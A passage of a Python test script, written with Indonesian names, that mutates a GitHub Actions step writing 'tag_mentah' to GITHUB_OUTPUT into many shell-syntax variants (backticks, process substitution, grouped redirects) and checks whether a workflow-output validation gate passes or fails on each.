    isi_baru26 = isi_aksi26.replace(
            baris_tulis26,
            baris_tulis26 + " $(true > /dev/null)", 1)
    assert isi_baru26 != isi_aksi26, \
        "suntikan aksi26 tidak menembak"
    with open(berkas_aksi26, "w", encoding="utf-8") as f:
        f.write(isi_baru26)
    rc, out = jalan(subekor, [sys.executable, GERBANG, "--semua"])
    periksa("redirect dalam substitusi ekor tak menimpa: gerbang lolos (Audit 899)",
            rc == 0)
    shutil.rmtree(subekor, ignore_errors=True)

    subarg = klon(tmp, "subarg")
    berkas_aksi27 = os.path.join(
        subarg, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi27, encoding="utf-8") as f:
        isi_aksi27 = f.read()
    baris_tulis27 = [b for b in isi_aksi27.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru27 = isi_aksi27.replace(
            baris_tulis27,
            baris_tulis27.replace(
                '>> "$GITHUB_OUTPUT"',
                '$(true >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru27 != isi_aksi27, \
        "suntikan aksi27 tidak menembak"
    with open(berkas_aksi27, "w", encoding="utf-8") as f:
        f.write(isi_baru27)
    rc, out = jalan(subarg, [sys.executable, GERBANG, "--semua"])
    periksa("redirect dalam substitusi argumen bukan produsen: gerbang gagal (Audit 900)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(subarg, ignore_errors=True)

    proses = klon(tmp, "proses")
    berkas_aksi28 = os.path.join(
        proses, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi28, encoding="utf-8") as f:
        isi_aksi28 = f.read()
    baris_tulis28 = [b for b in isi_aksi28.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru28 = isi_aksi28.replace(
            baris_tulis28,
            baris_tulis28.replace(
                '>> "$GITHUB_OUTPUT"',
                '>(cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru28 != isi_aksi28, \
        "suntikan aksi28 tidak menembak"
    with open(berkas_aksi28, "w", encoding="utf-8") as f:
        f.write(isi_baru28)
    rc, out = jalan(proses, [sys.executable, GERBANG, "--semua"])
    periksa("substitusi proses bukan produsen: gerbang gagal (Audit 901)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(proses, ignore_errors=True)

    proekor = klon(tmp, "proekor")
    berkas_aksi29 = os.path.join(
        proekor, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi29, encoding="utf-8") as f:
        isi_aksi29 = f.read()
    baris_tulis29 = [b for b in isi_aksi29.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru29 = isi_aksi29.replace(
            baris_tulis29,
            baris_tulis29 + " >(cat > /dev/null)", 1)
    assert isi_baru29 != isi_aksi29, \
        "suntikan aksi29 tidak menembak"
    with open(berkas_aksi29, "w", encoding="utf-8") as f:
        f.write(isi_baru29)
    rc, out = jalan(proekor, [sys.executable, GERBANG, "--semua"])
    periksa("substitusi proses ekor tak menimpa: gerbang lolos (Audit 902)",
            rc == 0)
    shutil.rmtree(proekor, ignore_errors=True)

    purba = klon(tmp, "purba")
    berkas_aksi30 = os.path.join(
        purba, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi30, encoding="utf-8") as f:
        isi_aksi30 = f.read()
    baris_tulis30 = [b for b in isi_aksi30.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru30 = isi_aksi30.replace(
            baris_tulis30,
            baris_tulis30.replace(
                '>> "$GITHUB_OUTPUT"',
                '`true >> "$GITHUB_OUTPUT" `'), 1)
    assert isi_baru30 != isi_aksi30, \
        "suntikan aksi30 tidak menembak"
    with open(berkas_aksi30, "w", encoding="utf-8") as f:
        f.write(isi_baru30)
    rc, out = jalan(purba, [sys.executable, GERBANG, "--semua"])
    periksa("substitusi backtick bukan produsen: gerbang gagal (Audit 903)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(purba, ignore_errors=True)

    purbaekor = klon(tmp, "purbaekor")
    berkas_aksi31 = os.path.join(
        purbaekor, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi31, encoding="utf-8") as f:
        isi_aksi31 = f.read()
    baris_tulis31 = [b for b in isi_aksi31.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru31 = isi_aksi31.replace(
            baris_tulis31,
            baris_tulis31 + " `true > /dev/null`", 1)
    assert isi_baru31 != isi_aksi31, \
        "suntikan aksi31 tidak menembak"
    with open(berkas_aksi31, "w", encoding="utf-8") as f:
        f.write(isi_baru31)
    rc, out = jalan(purbaekor, [sys.executable, GERBANG, "--semua"])
    periksa("backtick ekor tak menimpa: gerbang lolos (Audit 904)",
            rc == 0)
    shutil.rmtree(purbaekor, ignore_errors=True)

    grupcacat = klon(tmp, "grupcacat")
    berkas_aksi32 = os.path.join(
        grupcacat, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi32, encoding="utf-8") as f:
        isi_aksi32 = f.read()
    baris_tulis32 = [b for b in isi_aksi32.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indentasi32 = baris_tulis32[:len(baris_tulis32)
                                 - len(baris_tulis32.lstrip())]
    isi_baru32 = isi_aksi32.replace(
            baris_tulis32,
            indentasi32 + "{ " + baris_tulis32.strip() + " }", 1)
    assert isi_baru32 != isi_aksi32, \
        "suntikan aksi32 tidak menembak"
    with open(berkas_aksi32, "w", encoding="utf-8") as f:
        f.write(isi_baru32)
    rc, out = jalan(grupcacat, [sys.executable, GERBANG, "--semua"])
    periksa("grup tanpa titik-koma bukan produsen: gerbang gagal "
            "(Audit 905)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(grupcacat, ignore_errors=True)

    pecahsub = klon(tmp, "pecahsub")
    berkas_aksi33 = os.path.join(
        pecahsub, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi33, encoding="utf-8") as f:
        isi_aksi33 = f.read()
    baris_tulis33 = [b for b in isi_aksi33.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru33 = isi_aksi33.replace(
            baris_tulis33,
            baris_tulis33.replace(
                '>> "$GITHUB_OUTPUT"',
                '`echo x; echo y` >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru33 != isi_aksi33, \
        "suntikan aksi33 tidak menembak"
    with open(berkas_aksi33, "w", encoding="utf-8") as f:
        f.write(isi_baru33)
    rc, out = jalan(pecahsub, [sys.executable, GERBANG, "--semua"])
    periksa("pemisah dalam substitusi tak memecah: gerbang lolos "
            "(Audit 906)", rc == 0)
    shutil.rmtree(pecahsub, ignore_errors=True)

    pagartikus = klon(tmp, "pagartikus")
    berkas_aksi34 = os.path.join(
        pagartikus, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi34, encoding="utf-8") as f:
        isi_aksi34 = f.read()
    baris_tulis34 = [b for b in isi_aksi34.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru34 = isi_aksi34.replace(
            baris_tulis34,
            baris_tulis34.replace(
                '>> "$GITHUB_OUTPUT"',
                '`echo #` >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru34 != isi_aksi34, \
        "suntikan aksi34 tidak menembak"
    with open(berkas_aksi34, "w", encoding="utf-8") as f:
        f.write(isi_baru34)
    rc, out = jalan(pagartikus, [sys.executable, GERBANG, "--semua"])
    periksa("pagar dalam backtick bukan komentar: gerbang lolos "
            "(Audit 907)", rc == 0)
    shutil.rmtree(pagartikus, ignore_errors=True)

    luput = klon(tmp, "luput")
    berkas_aksi35 = os.path.join(
        luput, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi35, encoding="utf-8") as f:
        isi_aksi35 = f.read()
    baris_tulis35 = [b for b in isi_aksi35.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru35 = isi_aksi35.replace(
            baris_tulis35,
            baris_tulis35.replace(
                '>> "$GITHUB_OUTPUT"',
                '\\` >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru35 != isi_aksi35, \
        "suntikan aksi35 tidak menembak"
    with open(berkas_aksi35, "w", encoding="utf-8") as f:
        f.write(isi_baru35)
    rc, out = jalan(luput, [sys.executable, GERBANG, "--semua"])
    periksa("backtick ter-escape literal: gerbang lolos (Audit 908)",
            rc == 0)
    shutil.rmtree(luput, ignore_errors=True)

    luputpanah = klon(tmp, "luputpanah")
    berkas_aksi36 = os.path.join(
        luputpanah, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi36, encoding="utf-8") as f:
        isi_aksi36 = f.read()
    baris_tulis36 = [b for b in isi_aksi36.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru36 = isi_aksi36.replace(
            baris_tulis36,
            baris_tulis36.replace(
                '>> "$GITHUB_OUTPUT"',
                '> /dev/null \\> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru36 != isi_aksi36, \
        "suntikan aksi36 tidak menembak"
    with open(berkas_aksi36, "w", encoding="utf-8") as f:
        f.write(isi_baru36)
    rc, out = jalan(luputpanah, [sys.executable, GERBANG, "--semua"])
    periksa("panah ter-escape bukan penulisan: gerbang gagal "
            "(Audit 909)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(luputpanah, ignore_errors=True)

    tempelpro = klon(tmp, "tempelpro")
    berkas_aksi37 = os.path.join(
        tempelpro, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi37, encoding="utf-8") as f:
        isi_aksi37 = f.read()
    baris_tulis37 = [b for b in isi_aksi37.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru37 = isi_aksi37.replace(
            baris_tulis37,
            baris_tulis37.replace(
                '>> "$GITHUB_OUTPUT"',
                '>>(cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru37 != isi_aksi37, \
        "suntikan aksi37 tidak menembak"
    with open(berkas_aksi37, "w", encoding="utf-8") as f:
        f.write(isi_baru37)
    rc, out = jalan(tempelpro, [sys.executable, GERBANG, "--semua"])
    periksa("target subshell menempel bukan produsen: gerbang gagal "
            "(Audit 910)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(tempelpro, ignore_errors=True)

    jarakpro = klon(tmp, "jarakpro")
    berkas_aksi38 = os.path.join(
        jarakpro, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi38, encoding="utf-8") as f:
        isi_aksi38 = f.read()
    baris_tulis38 = [b for b in isi_aksi38.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru38 = isi_aksi38.replace(
            baris_tulis38,
            baris_tulis38.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru38 != isi_aksi38, \
        "suntikan aksi38 tidak menembak"
    with open(berkas_aksi38, "w", encoding="utf-8") as f:
        f.write(isi_baru38)
    rc, out = jalan(jarakpro, [sys.executable, GERBANG, "--semua"])
    periksa("target substitusi proses berjarak produsen: gerbang "
            "lolos (Audit 911)", rc == 0)
    shutil.rmtree(jarakpro, ignore_errors=True)

    grupredir = klon(tmp, "grupredir")
    berkas_aksi39 = os.path.join(
        grupredir, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi39, encoding="utf-8") as f:
        isi_aksi39 = f.read()
    baris_tulis39 = [b for b in isi_aksi39.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indentasi39 = baris_tulis39[:len(baris_tulis39)
                                - len(baris_tulis39.lstrip())]
    inti39 = baris_tulis39.strip().replace(
        ' >> "$GITHUB_OUTPUT"', "")
    isi_baru39 = isi_aksi39.replace(
            baris_tulis39,
            indentasi39 + "{ " + inti39
            + "; } >> \"$GITHUB_OUTPUT\"", 1)
    assert isi_baru39 != isi_aksi39, \
        "suntikan aksi39 tidak menembak"
    with open(berkas_aksi39, "w", encoding="utf-8") as f:
        f.write(isi_baru39)
    rc, out = jalan(grupredir, [sys.executable, GERBANG, "--semua"])
    periksa("redirect tingkat grup produsen: gerbang lolos "
            "(Audit 912)", rc == 0)
    shutil.rmtree(grupredir, ignore_errors=True)

    kurungtempel = klon(tmp, "kurungtempel")
    berkas_aksi40 = os.path.join(
        kurungtempel, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi40, encoding="utf-8") as f:
        isi_aksi40 = f.read()
    baris_tulis40 = [b for b in isi_aksi40.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indentasi40 = baris_tulis40[:len(baris_tulis40)
                                - len(baris_tulis40.lstrip())]
    isi_baru40 = isi_aksi40.replace(
            baris_tulis40,
            indentasi40 + "{" + baris_tulis40.strip() + "; }", 1)
    assert isi_baru40 != isi_aksi40, \
        "suntikan aksi40 tidak menembak"
    with open(berkas_aksi40, "w", encoding="utf-8") as f:
        f.write(isi_baru40)
    rc, out = jalan(kurungtempel, [sys.executable, GERBANG, "--semua"])
    periksa("kurung menempel bukan grup: gerbang gagal (Audit 913)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(kurungtempel, ignore_errors=True)

    grupsendiri = klon(tmp, "grupsendiri")
    berkas_aksi41 = os.path.join(
        grupsendiri, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi41, encoding="utf-8") as f:
        isi_aksi41 = f.read()
    baris_tulis41 = [b for b in isi_aksi41.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indentasi41 = baris_tulis41[:len(baris_tulis41)
                                - len(baris_tulis41.lstrip())]
    inti41 = baris_tulis41.strip().replace(
        '>> "$GITHUB_OUTPUT"', '> /dev/null')
    isi_baru41 = isi_aksi41.replace(
            baris_tulis41,
            indentasi41 + "{ " + inti41
            + "; } >> \"$GITHUB_OUTPUT\"", 1)
    assert isi_baru41 != isi_aksi41, \
        "suntikan aksi41 tidak menembak"
    with open(berkas_aksi41, "w", encoding="utf-8") as f:
        f.write(isi_baru41)
    rc, out = jalan(grupsendiri, [sys.executable, GERBANG, "--semua"])
    periksa("echo grup ber-redirect sendiri bukan kandidat: gerbang "
            "gagal (Audit 914)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(grupsendiri, ignore_errors=True)

    kulitredir = klon(tmp, "kulitredir")
    berkas_aksi42 = os.path.join(
        kulitredir, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi42, encoding="utf-8") as f:
        isi_aksi42 = f.read()
    baris_tulis42 = [b for b in isi_aksi42.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    indentasi42 = baris_tulis42[:len(baris_tulis42)
                                - len(baris_tulis42.lstrip())]
    inti42 = baris_tulis42.strip().replace(
        ' >> "$GITHUB_OUTPUT"', "")
    isi_baru42 = isi_aksi42.replace(
            baris_tulis42,
            indentasi42 + "( " + inti42
            + "; ) >> \"$GITHUB_OUTPUT\"", 1)
    assert isi_baru42 != isi_aksi42, \
        "suntikan aksi42 tidak menembak"
    with open(berkas_aksi42, "w", encoding="utf-8") as f:
        f.write(isi_baru42)
    rc, out = jalan(kulitredir, [sys.executable, GERBANG, "--semua"])
    periksa("redirect tingkat subshell produsen: gerbang lolos "
            "(Audit 915)", rc == 0)
    shutil.rmtree(kulitredir, ignore_errors=True)

    proseimbang = klon(tmp, "proseimbang")
    berkas_aksi43 = os.path.join(
        proseimbang, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi43, encoding="utf-8") as f:
        isi_aksi43 = f.read()
    baris_tulis43 = [b for b in isi_aksi43.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru43 = isi_aksi43.replace(
            baris_tulis43,
            baris_tulis43.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru43 != isi_aksi43, \
        "suntikan aksi43 tidak menembak"
    with open(berkas_aksi43, "w", encoding="utf-8") as f:
        f.write(isi_baru43)
    rc, out = jalan(proseimbang, [sys.executable, GERBANG, "--semua"])
    periksa("target substitusi tak seimbang bukan produsen: gerbang "
            "gagal (Audit 916)",
            rc != 0 and rc != 124 and "tag_mentah" in out
            and "tak pernah ditulis" in out)
    shutil.rmtree(proseimbang, ignore_errors=True)

    prosisa = klon(tmp, "prosisa")
    berkas_aksi44 = os.path.join(
        prosisa, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi44, encoding="utf-8") as f:
        isi_aksi44 = f.read()
    baris_tulis44 = [b for b in isi_aksi44.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru44 = isi_aksi44.replace(
            baris_tulis44,
            baris_tulis44.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(cat > /tmp/lain) >> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru44 != isi_aksi44, \
        "suntikan aksi44 tidak menembak"
    with open(berkas_aksi44, "w", encoding="utf-8") as f:
        f.write(isi_baru44)
    rc, out = jalan(prosisa, [sys.executable, GERBANG, "--semua"])
    periksa("redirect sah sesudah target substitusi: gerbang lolos "
            "(Audit 917)", rc == 0)
    shutil.rmtree(prosisa, ignore_errors=True)

    potongluput = klon(tmp, "potongluput")
    berkas_aksi45 = os.path.join(
        potongluput, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi45, encoding="utf-8") as f:
        isi_aksi45 = f.read()
    baris_tulis45 = [b for b in isi_aksi45.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru45 = isi_aksi45.replace(
            baris_tulis45,
            baris_tulis45.replace(
                '>> "$GITHUB_OUTPUT"',
                '\\` >> "$GITHUB_OUTPUT" # dulu > /tmp/lain'), 1)
    assert isi_baru45 != isi_aksi45, \
        "suntikan aksi45 tidak menembak"
    with open(berkas_aksi45, "w", encoding="utf-8") as f:
        f.write(isi_baru45)
    rc, out = jalan(potongluput, [sys.executable, GERBANG, "--semua"])
    periksa("komentar sesudah backtick literal terpotong: gerbang "
            "lolos (Audit 918)", rc == 0)
    shutil.rmtree(potongluput, ignore_errors=True)

    parameter = klon(tmp, "parameter")
    berkas_aksi46 = os.path.join(
        parameter, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi46, encoding="utf-8") as f:
        isi_aksi46 = f.read()
    baris_tulis46 = [b for b in isi_aksi46.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru46 = isi_aksi46.replace(
            baris_tulis46,
            baris_tulis46.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" ${x:-a>b}; }'), 1)
    assert isi_baru46 != isi_aksi46, \
        "suntikan aksi46 tidak menembak"
    with open(berkas_aksi46, "w", encoding="utf-8") as f:
        f.write(isi_baru46)
    rc, out = jalan(parameter, [sys.executable, GERBANG, "--semua"])
    periksa("panah di nilai bawaan ekspansi tak menyaring kandidat: "
            "gerbang lolos (Audit 919)", rc == 0)
    shutil.rmtree(parameter, ignore_errors=True)

    sarang = klon(tmp, "sarang")
    berkas_aksi47 = os.path.join(
        sarang, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi47, encoding="utf-8") as f:
        isi_aksi47 = f.read()
    baris_tulis47 = [b for b in isi_aksi47.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru47 = isi_aksi47.replace(
            baris_tulis47,
            '        run: |\n'
            '          TAG="v1"\n'
            '          { ( echo "tag_mentah=$TAG"; ) > /dev/null; } '
            '>> "$GITHUB_OUTPUT"\n', 1)
    assert isi_baru47 != isi_aksi47, \
        "suntikan aksi47 tidak menembak"
    with open(berkas_aksi47, "w", encoding="utf-8") as f:
        f.write(isi_baru47)
    rc, out = jalan(sarang, [sys.executable, GERBANG, "--semua"])
    periksa("redirect dalam mengalahkan kredit luar: gerbang gagal "
            "(Audit 920)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(sarang, ignore_errors=True)

    sarangbalik = klon(tmp, "sarangbalik")
    berkas_aksi48 = os.path.join(
        sarangbalik, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi48, encoding="utf-8") as f:
        isi_aksi48 = f.read()
    # Audit 1440: jarum lama skenario ini (blok run:
    # versi awal action) sudah tak ada di action.yml
    # sehingga suntikannya tak pernah menembak dan
    # skenario diam-diam menguji pohon bersih. Jarum
    # kini baris tag_mentah yang hidup, diganti
    # susunan Audit 921 yang persis: redirect
    # subshell-DALAM ke $GITHUB_OUTPUT mengesahkan
    # tulisan walau grup luarnya ke /dev/null (bentuk
    # sebaliknya — dalam /dev/null, luar output —
    # milik Audit 920 dan wajib GAGAL).
    isi_baru48 = isi_aksi48.replace(
            '        echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"\n',
            '        { ( echo "tag_mentah=$TAG"; ) '
            '>> "$GITHUB_OUTPUT"; } > /dev/null\n', 1)
    assert isi_baru48 != isi_aksi48, \
        "suntikan aksi48 tidak menembak"
    with open(berkas_aksi48, "w", encoding="utf-8") as f:
        f.write(isi_baru48)
    rc, out = jalan(sarangbalik, [sys.executable, GERBANG, "--semua"])
    periksa("redirect subshell-dalam mengesahkan kandidat: gerbang "
            "lolos (Audit 921)", rc == 0)
    shutil.rmtree(sarangbalik, ignore_errors=True)

    kurungutip = klon(tmp, "kurungutip")
    berkas_aksi49 = os.path.join(
        kurungutip, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi49, encoding="utf-8") as f:
        isi_aksi49 = f.read()
    baris_tulis49 = [b for b in isi_aksi49.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru49 = isi_aksi49.replace(
            baris_tulis49,
            baris_tulis49.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(echo "("; cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru49 != isi_aksi49, \
        "suntikan aksi49 tidak menembak"
    with open(berkas_aksi49, "w", encoding="utf-8") as f:
        f.write(isi_baru49)
    rc, out = jalan(kurungutip, [sys.executable, GERBANG, "--semua"])
    periksa("kurung berkutip di target substitusi tak membatalkan "
            "vonis: gerbang lolos (Audit 922)", rc == 0)
    shutil.rmtree(kurungutip, ignore_errors=True)

    pagarkata = klon(tmp, "pagarkata")
    berkas_aksi50 = os.path.join(
        pagarkata, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi50, encoding="utf-8") as f:
        isi_aksi50 = f.read()
    baris_tulis50 = [b for b in isi_aksi50.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru50 = isi_aksi50.replace(
            baris_tulis50,
            baris_tulis50.replace(
                'echo "tag_mentah=$TAG"',
                'echo "tag_mentah=$TAG" x\\ #'), 1)
    assert isi_baru50 != isi_aksi50, \
        "suntikan aksi50 tidak menembak"
    with open(berkas_aksi50, "w", encoding="utf-8") as f:
        f.write(isi_baru50)
    rc, out = jalan(pagarkata, [sys.executable, GERBANG, "--semua"])
    periksa("pagar tengah kata sesudah spasi ter-escape bukan "
            "komentar: gerbang lolos (Audit 923)", rc == 0)
    shutil.rmtree(pagarkata, ignore_errors=True)

    grupgeser = klon(tmp, "grupgeser")
    berkas_aksi51 = os.path.join(
        grupgeser, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi51, encoding="utf-8") as f:
        isi_aksi51 = f.read()
    baris_tulis51 = [b for b in isi_aksi51.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru51 = isi_aksi51.replace(
            baris_tulis51,
            baris_tulis51.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" }'), 1)
    assert isi_baru51 != isi_aksi51, \
        "suntikan aksi51 tidak menembak"
    with open(berkas_aksi51, "w", encoding="utf-8") as f:
        f.write(isi_baru51)
    rc, out = jalan(grupgeser, [sys.executable, GERBANG, "--semua"])
    periksa("grup tak sah bergeser redirect tetap ditolak: gerbang "
            "gagal (Audit 924)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(grupgeser, ignore_errors=True)

    paramsub = klon(tmp, "paramsub")
    berkas_aksi52 = os.path.join(
        paramsub, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi52, encoding="utf-8") as f:
        isi_aksi52 = f.read()
    baris_tulis52 = [b for b in isi_aksi52.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru52 = isi_aksi52.replace(
            baris_tulis52,
            baris_tulis52.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG" ${x:-$(echo })>y}; }'), 1)
    assert isi_baru52 != isi_aksi52, \
        "suntikan aksi52 tidak menembak"
    with open(berkas_aksi52, "w", encoding="utf-8") as f:
        f.write(isi_baru52)
    rc, out = jalan(paramsub, [sys.executable, GERBANG, "--semua"])
    periksa("kurung isi substitusi tak menutup ekspansi: gerbang "
            "lolos (Audit 925)", rc == 0)
    shutil.rmtree(paramsub, ignore_errors=True)

    aritmetika = klon(tmp, "aritmetika")
    berkas_aksi53 = os.path.join(
        aritmetika, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi53, encoding="utf-8") as f:
        isi_aksi53 = f.read()
    baris_tulis53 = [b for b in isi_aksi53.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru53 = isi_aksi53.replace(
            baris_tulis53,
            baris_tulis53.replace(
                'echo "tag_mentah=$TAG"',
                '{ (( 1 > 0 )); echo "tag_mentah=$TAG"; }'), 1)
    assert isi_baru53 != isi_aksi53, \
        "suntikan aksi53 tidak menembak"
    with open(berkas_aksi53, "w", encoding="utf-8") as f:
        f.write(isi_baru53)
    rc, out = jalan(aritmetika, [sys.executable, GERBANG, "--semua"])
    periksa("operator aritmetika bukan subshell gadungan: gerbang "
            "lolos (Audit 926)", rc == 0)
    shutil.rmtree(aritmetika, ignore_errors=True)

    kurungluput = klon(tmp, "kurungluput")
    berkas_aksi54 = os.path.join(
        kurungluput, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi54, encoding="utf-8") as f:
        isi_aksi54 = f.read()
    baris_tulis54 = [b for b in isi_aksi54.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru54 = isi_aksi54.replace(
            baris_tulis54,
            baris_tulis54.replace(
                '>> "$GITHUB_OUTPUT"',
                '> >(echo \\(; cat >> "$GITHUB_OUTPUT")'), 1)
    assert isi_baru54 != isi_aksi54, \
        "suntikan aksi54 tidak menembak"
    with open(berkas_aksi54, "w", encoding="utf-8") as f:
        f.write(isi_baru54)
    rc, out = jalan(kurungluput, [sys.executable, GERBANG, "--semua"])
    periksa("kurung ter-escape di target substitusi tak membatalkan "
            "vonis: gerbang lolos (Audit 927)", rc == 0)
    shutil.rmtree(kurungluput, ignore_errors=True)

    polakutip = klon(tmp, "polakutip")
    berkas_aksi55 = os.path.join(
        polakutip, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi55, encoding="utf-8") as f:
        isi_aksi55 = f.read()
    baris_tulis55 = [b for b in isi_aksi55.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru55 = isi_aksi55.replace(
            baris_tulis55,
            baris_tulis55.replace(
                'echo "tag_mentah=$TAG"',
                '{ echo "tag_mentah=$TAG } >> x"; }'), 1)
    assert isi_baru55 != isi_aksi55, \
        "suntikan aksi55 tidak menembak"
    with open(berkas_aksi55, "w", encoding="utf-8") as f:
        f.write(isi_baru55)
    rc, out = jalan(polakutip, [sys.executable, GERBANG, "--semua"])
    periksa("pola kurung di dalam string argumen bukan kurung "
            "argumen: gerbang lolos (Audit 928)", rc == 0)
    shutil.rmtree(polakutip, ignore_errors=True)

    grupgeser2 = klon(tmp, "grupgeser2")
    berkas_aksi56 = os.path.join(
        grupgeser2, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi56, encoding="utf-8") as f:
        isi_aksi56 = f.read()
    baris_tulis56 = [b for b in isi_aksi56.splitlines()
                     if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru56 = isi_aksi56.replace(
            baris_tulis56,
            baris_tulis56.replace(
                'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
                '{ echo "tag_mentah=$TAG" } | cat '
                '>> "$GITHUB_OUTPUT"'), 1)
    assert isi_baru56 != isi_aksi56, \
        "suntikan aksi56 tidak menembak"
    with open(berkas_aksi56, "w", encoding="utf-8") as f:
        f.write(isi_baru56)
    rc, out = jalan(grupgeser2, [sys.executable, GERBANG, "--semua"])
    periksa("grup tak sah bergeser pipa tetap ditolak: gerbang "
            "gagal (Audit 929)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(grupgeser2, ignore_errors=True)

    hitung = klon(tmp, "hitung")
    berkas_aksi57 = os.path.join(
        hitung, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi57, encoding="utf-8") as f:
        isi_aksi57 = f.read()
    baris_tulis57 = [b for b in isi_aksi57.splitlines()
